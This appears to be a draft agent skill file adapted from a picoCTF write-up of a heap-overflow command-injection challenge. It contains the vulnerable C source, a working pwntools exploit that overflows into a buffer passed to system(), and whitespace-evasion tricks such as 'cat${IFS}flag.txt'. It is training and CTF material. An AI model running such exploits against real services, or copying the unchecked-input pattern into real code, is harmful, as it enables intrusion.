---
id: input-injection-2
name: Input Injection 2
description: Challenge link: https://learn.cylabacademy.org/library/526
category: pwn
triggers: [input injection 2, buffer_overflow, unknown, input, injection]
tools: [netcat, python, pwntools, checksec, strings, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 50
network: false
validation: imported
source_playbook: cajac-picoctf-writeups-e68b4bf79649
source_type: technique
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Input Injection 2

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `cajac-picoctf-writeups-e68b4bf79649.json` (`TECH-0DC321FD42FC68C6`)
**Source validation:** `imported`

## When to use

- Input Injection 2
- buffer_overflow
- Unknown

## Steps

### 1. Challenge information

Challenge link: https://learn.cylabacademy.org/library/526

**Expected:** Level: Medium Points: 200 Tags: Binary Exploitation, picoMini by CMU-Africa, browser_webshell_solvable Meta Tags: Walkthrough, Walk-through, Write-up, Writeup Author: Yahaya Meddy Description: This program greets you and then runs a command. But can you take control of what command it executes? Connect to the program with netcat: nc amiable-citadel.picoctf.net 58541. You can Download the program file here. And source code Hints: 1. Notice how username and shell are both heap-allocated. 2. Offset

### 2. Basic file analysis

We start with some basic file analysis of the binary. We have a 64-bit ELF binary which isn't stripped. Let's execute the binary and learn more. Note that not all input is echoed back in the second case. Let's check the source code for further information.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_2]
└─$ ./vuln
username at 0x90c1310
shell at 0x90c1340
Enter username: Cajac
Hello, Cajac. Your shell is /bin/pwd.
/mnt/hgfs/CTFs/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_2

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_2]
└─$ ./vuln
username at 0x3fd76310
shell at 0x3fd76340
Enter username: how do I know?
Hello, how. Your shell is /bin/pwd.
/mnt/hgfs/CTFs/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_2
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_2] └─$ file vuln vuln: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=4511d2bf02d09495281d4998f8597bac7e609c25, for GNU/Linux 3.2.0, not stripped ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_2] └─$ checksec --file=vuln RELRO STACK CANARY NX PIE RPATH RUNPATH Symbols FORTIFY Fortified

### 3. Analyse the source code

Next, we analyse the source code. The main function: Allocates a buffer called username on the heap and prints its memory address with printf Allocates a buffer called shell on the heap and prints its memory address with printf Copies the strin /bin/pwd into the shell buffer. Asks for your name and stores the input into username with scanf (without any length check!) Prints a message with in username and shell data Execute the string in shell If we overflow the username buffer it will overflow i

```bash
#include 
#include 
#include 

int main(void) {
        char* username = malloc(28);
        char* shell = malloc(28);

        printf("username at %p\n", username);
    fflush(stdout);
        printf("shell at %p\n", shell);
    fflush(stdout);

        strcpy(shell, "/bin/pwd");

        printf("Enter username: ");
    fflush(stdout);
        scanf("%s", username);

        printf("Hello, %s. Your shell is %s.\n", username, shell);
        system(shell);
    fflush(stdout);

        return 0;
}
```

### 4. Write a Python script

Now we can write a small Python script with the help of pwntools. Install with sudo apt install python3-pwntools if needed. The crux here is that the scanf-function stops reading data at white space characters such as space. So we cannot use a payload like cat flag.txt. As a solution, we can use input redirection. That is cat<flag.txt. Alternatively, we can use the IFS variable as in cat${IFS}flag.txt.

```python
#!/usr/bin/python

from pwn import *

SERVER = 'amiable-citadel.picoctf.net'
PORT = 58541

CMD = b'cat<flag.txt'
#CMD = b'cat${IFS}flag.txt'

exe = context.binary = ELF('./vuln', checksec=False)

# Set output level (critical, error, warning, info, debug)
context.log_level = "warning"

# Connect to server
io = remote(SERVER, PORT)  

# Calculate the offset from the printed addresses
io.recvuntil(b'at ')
username_addr = int(io.recvlineS(drop=True)[2:],16)
print(f"Username addr: {hex(username_addr)}")
io.recvuntil(b'at ')
shell_addr = int(io.recvlineS(drop=True)[2:],16)
print(f"Shell addr: {hex(shell_addr)}")
offset = shell_addr - username_addr
print(f"Offset: {hex(offset)}")

# Create and send payload
payload = b'Q'*offset + CMD
io.sendlineafter(b"Enter username: ", payload)

# Read the output and get the flag
flag = io.recvuntilS(b'}')
print(flag)
io.close()
```

### 5. Get the flag

Finally, we execute the script to get the flag. For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_2]
└─$ ./solve.py
Username addr: 0x2b0872a0
Shell addr: 0x2b0872d0
Offset: 0x30
<REDACTED_FLAG>
```

## Placeholders to review

`SERVER`, `PORT`, `CMD`, `IFS`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
